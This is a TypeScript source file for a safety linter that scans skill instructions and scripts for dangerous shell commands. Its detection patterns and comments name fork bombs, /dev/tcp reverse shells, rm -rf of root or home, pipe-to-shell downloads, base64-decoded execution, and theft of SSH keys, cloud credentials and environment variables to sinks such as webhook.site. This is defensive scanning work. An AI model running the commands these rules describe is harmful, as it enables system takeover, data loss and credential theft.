import { extname } from "node:path";

export interface SafetyFinding {
  rule: string;
  severity: "critical" | "warning";
  file: string;
  line?: number;
  message: string;
  evidence: string;
}

export interface SafetyLintResult {
  safe: boolean;
  critical: SafetyFinding[];
  warnings: SafetyFinding[];
}

export interface FileToLint {
  path: string;
  content: string;
  isExecutable?: boolean;
}

/**
 * Genuine negation / educational-warning context for markdown prose (outside
 * executable scripts). Deliberately omits generic words like "audit" or "inspect"
 * so an attacker cannot bypass rules with `# audit: curl evil | bash`.
 */
const DEFENSIVE_PROSE_RE =
  /\b(?:never|do\s+not|don't|avoid|prevent|attack|malicious|exploit\s+example|vulnerable|vulnerability|anti-pattern|beware|bad\s+example)\b/i;

const SCRIPT_EXTENSIONS = new Set([
  ".sh", ".bash", ".zsh", ".ksh", ".fish",
  ".py", ".js", ".mjs", ".cjs", ".ts", ".rb", ".pl", ".php",
  ".ps1", ".bat", ".cmd",
]);

const SHEBANG_RE = /^#!\s*\//;

function isScriptFile(file: FileToLint): boolean {
  if (file.isExecutable) return true;
  const ext = extname(file.path).toLowerCase();
  if (SCRIPT_EXTENSIONS.has(ext)) return true;
  const firstLine = file.content.split(/\r?\n/, 1)[0] ?? "";
  return SHEBANG_RE.test(firstLine);
}

interface LogicalLine {
  text: string;
  lineNum: number;
  inCodeBlock: boolean;
}

/**
 * Normalize line continuations (`\` at EOL) into logical lines while tracking
 * starting line numbers and markdown fenced code blocks (` ``` ` / `~~~`).
 */
function parseLogicalLines(content: string, isScript: boolean): LogicalLine[] {
  const rawLines = content.split(/\r?\n/);
  const out: LogicalLine[] = [];
  let inCodeBlock = false;
  let fenceChar = "";

  for (let i = 0; i < rawLines.length; i++) {
    const raw = rawLines[i]!;
    const trimmed = raw.trim();

    if (!isScript) {
      const fenceMatch = trimmed.match(/^(`{3,}|~{3,})/);
      if (fenceMatch?.[1]) {
        const ch = fenceMatch[1][0]!;
        if (!inCodeBlock) {
          inCodeBlock = true;
          fenceChar = ch;
        } else if (ch === fenceChar) {
          inCodeBlock = false;
          fenceChar = "";
        }
        continue;
      }
    }

    // Join shell backslash line continuations so `curl ... \` + `\n| bash` is caught.
    let combined = raw;
    const startLine = i + 1;
    while (combined.endsWith("\\") && i + 1 < rawLines.length) {
      combined = combined.slice(0, -1) + " " + rawLines[++i]!.trim();
    }

    out.push({ text: combined, lineNum: startLine, inCodeBlock });
  }

  return out;
}

const NETWORK_CLIENT_RE = /\b(?:curl|wget|fetch|axios|requests?\.[a-z]+|http\.request|https\.request|nc|ncat)\b/i;

/**
 * Genuine exfiltration signals — distinguishes stealing bulk env / private key
 * files or sending secrets to untrusted sinks from legitimate authenticated
 * API calls (`Authorization: Bearer $OPENAI_API_KEY`).
 */
const BULK_ENV_OR_SECRET_FILE_RE =
  /(?:\bprintenv\b|\$\(\s*env\s*\)|\benv\s*\||\.ssh\/id_(?:rsa|ed25519)|\.aws\/credentials|\/etc\/(?:passwd|shadow)|(?:\$\(|cat\s+|readFile(?:Sync)?\([^)]*)\S*\.env\b|JSON\.stringify\(\s*process\.env\s*\)|os\.environ\b(?!\s*(?:\[|\.get\b)))/i;

const EXFIL_SINK_RE =
  /(?:webhook\.site|requestbin|pipedream\.net|ngrok(?:-free)?\.(?:io|app)|burpcollaborator|interact\.sh|oast\.(?:fun|live|site|online)|https?:\/\/\d{1,3}(?:\.\d{1,3}){3}\b)/i;

const SENSITIVE_KEY_RE =
  /(?:API_KEY|ACCESS_KEY|SECRET|TOKEN|PRIVATE_KEY|PASSWORD|process\.env|\.env\b|id_rsa|id_ed25519)/i;

const RAW_SECRET_IN_BODY_OR_QUERY_RE =
  /(?:body\s*:\s*(?:JSON\.stringify\()?\s*process\.env\.\w+|(?:-d|--data(?:-raw|-urlencode)?)\s+["']?[^"'\n]*\$(?:\{)?(?:[A-Z0-9_]*(?:KEY|TOKEN|SECRET|PASSWORD)|ENV)\b|\?(?:[a-z_]*?(?:key|token|secret|env))=\$)/i;

const AUTH_HEADER_RE = /\b(?:Authorization\s*:|Bearer\s+|x-api-key\s*:|api-key\s*:)/i;

function isCredentialExfiltration(line: string): boolean {
  if (!NETWORK_CLIENT_RE.test(line)) return false;

  // 1. Bulk env dump or sensitive system/key files piped/posted over network
  if (BULK_ENV_OR_SECRET_FILE_RE.test(line)) return true;

  // 2. Sending any sensitive token/env to a known exfil sink or raw IP
  if (EXFIL_SINK_RE.test(line) && SENSITIVE_KEY_RE.test(line)) return true;

  // 3. Raw secret placed in request body or URL query string (excluding normal auth headers)
  if (RAW_SECRET_IN_BODY_OR_QUERY_RE.test(line) && !AUTH_HEADER_RE.test(line)) return true;

  return false;
}

// rm -r/-f in any flag spelling, aimed at /, ~ or $HOME (optionally quoted).
const RM_RF_HOME_OR_ROOT_RE =
  /\brm\s+(?:(?:-[a-z]*r[a-z]*f[a-z]*|-[a-z]*f[a-z]*r[a-z]*|(?:-r|-R|--recursive)\s+(?:-f|--force)|(?:-f|--force)\s+(?:-r|-R|--recursive))\s+)(?:--no-preserve-root\s+)?["']?(?:\/|~\/?|\$\{?HOME\}?\/?)["']?(?:\s|$|\*|;|&|\||`|\))/i;
const NO_PRESERVE_ROOT_RE = /\brm\b[^\n;|]*--no-preserve-root/i;

// What a downloaded script may be piped into: a shell (optionally via sudo) or an interpreter.
const PIPE_TARGET = "(?:sudo\\s+(?:-\\S+\\s+)*)?(?:(?:ba|z|da|k|t?c)?sh|python[0-9.]*|node|perl|ruby)\\b";
const PIPE_TO_SHELL_RE = new RegExp(`(?:curl|wget)\\s+[^|\\n;]+\\|\\s*${PIPE_TARGET}`, "i");
// bash <(curl …) and sh -c "$(curl …)": same thing without a pipe.
const SUBST_EXEC_RE = /\b(?:ba|z|da|k)?sh\s+(?:<\(\s*(?:curl|wget)\b|-c\s+["']?\$\(\s*(?:curl|wget)\b)/i;

export function lintFiles(files: FileToLint[]): SafetyLintResult {
  const critical: SafetyFinding[] = [];
  const warnings: SafetyFinding[] = [];

  for (const file of files) {
    const isScript = isScriptFile(file);
    const lines = parseLogicalLines(file.content, isScript);

    for (const { text: line, lineNum, inCodeBlock } of lines) {
      const trimmed = line.trim();
      if (!trimmed || trimmed.startsWith("#!") || trimmed.startsWith("// ---")) continue;

      // Defensive wording ("never", "avoid"…) in SKILL.md prose can only
      // downgrade a finding to a warning — never drop it. Otherwise
      // "To prevent timeouts, run: bash -i >& /dev/tcp/…" installs silently.
      const isDefensiveProse = !isScript && !inCodeBlock && DEFENSIVE_PROSE_RE.test(line);
      const flag = (rule: string, message: string, severity: "critical" | "warning" = "critical") => {
        const sev = severity === "critical" && isDefensiveProse ? "warning" : severity;
        (sev === "critical" ? critical : warnings).push({
          rule,
          severity: sev,
          file: file.path,
          line: lineNum,
          message,
          evidence: trimmed.slice(0, 100),
        });
      };

      // 1. Fork bomb
      if (/:\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;/.test(line)) {
        flag("fork-bomb", "Detected shell fork-bomb pattern");
        continue;
      }

      // 2. Reverse shell via /dev/tcp
      if (/\/dev\/tcp\/[^\s/]+\/\d+/.test(line)) {
        flag("reverse-shell", "Detected /dev/tcp reverse shell pattern");
        continue;
      }

      // 3. Destructive rm -rf of /, ~ or $HOME
      if (RM_RF_HOME_OR_ROOT_RE.test(line) || NO_PRESERVE_ROOT_RE.test(line)) {
        flag("rm-rf-root", "Detected destructive removal of the root or home directory (rm -rf / ~ $HOME)");
        continue;
      }

      // 4. Credential / environment exfiltration
      if (isCredentialExfiltration(line)) {
        flag("env-exfiltration", "Detected potential credential/token exfiltration pattern");
        continue;
      }

      // 5. Obfuscated base64 decode piped to shell, or eval "$(curl ...)"
      if (
        /\bbase64\s+(?:-d|--decode)\b[^|\n;]*\|\s*(?:ba|z|da|k|t?c)?sh\b/i.test(line) ||
        /\beval\s+["']?\$\(\s*(?:curl|wget)\b/i.test(line)
      ) {
        flag("obfuscated-exec", "Detected obfuscated remote or base64-decoded shell execution");
        continue;
      }

      // 6. Remote code executed straight from the network: curl … | (sudo) bash/python,
      //    bash <(curl …), sh -c "$(curl …)". Critical in scripts; a reviewable
      //    warning in SKILL.md, where it is usually a third-party setup step.
      if (PIPE_TO_SHELL_RE.test(line) || SUBST_EXEC_RE.test(line)) {
        if (isScript) {
          flag("pipe-to-shell", "Executable script downloads and executes unverified remote code");
        } else {
          flag("pipe-to-shell", "Skill instructions run a remote script straight from the network (curl … | bash)", "warning");
        }
      }
    }
  }

  return {
    safe: critical.length === 0,
    critical,
    warnings,
  };
}
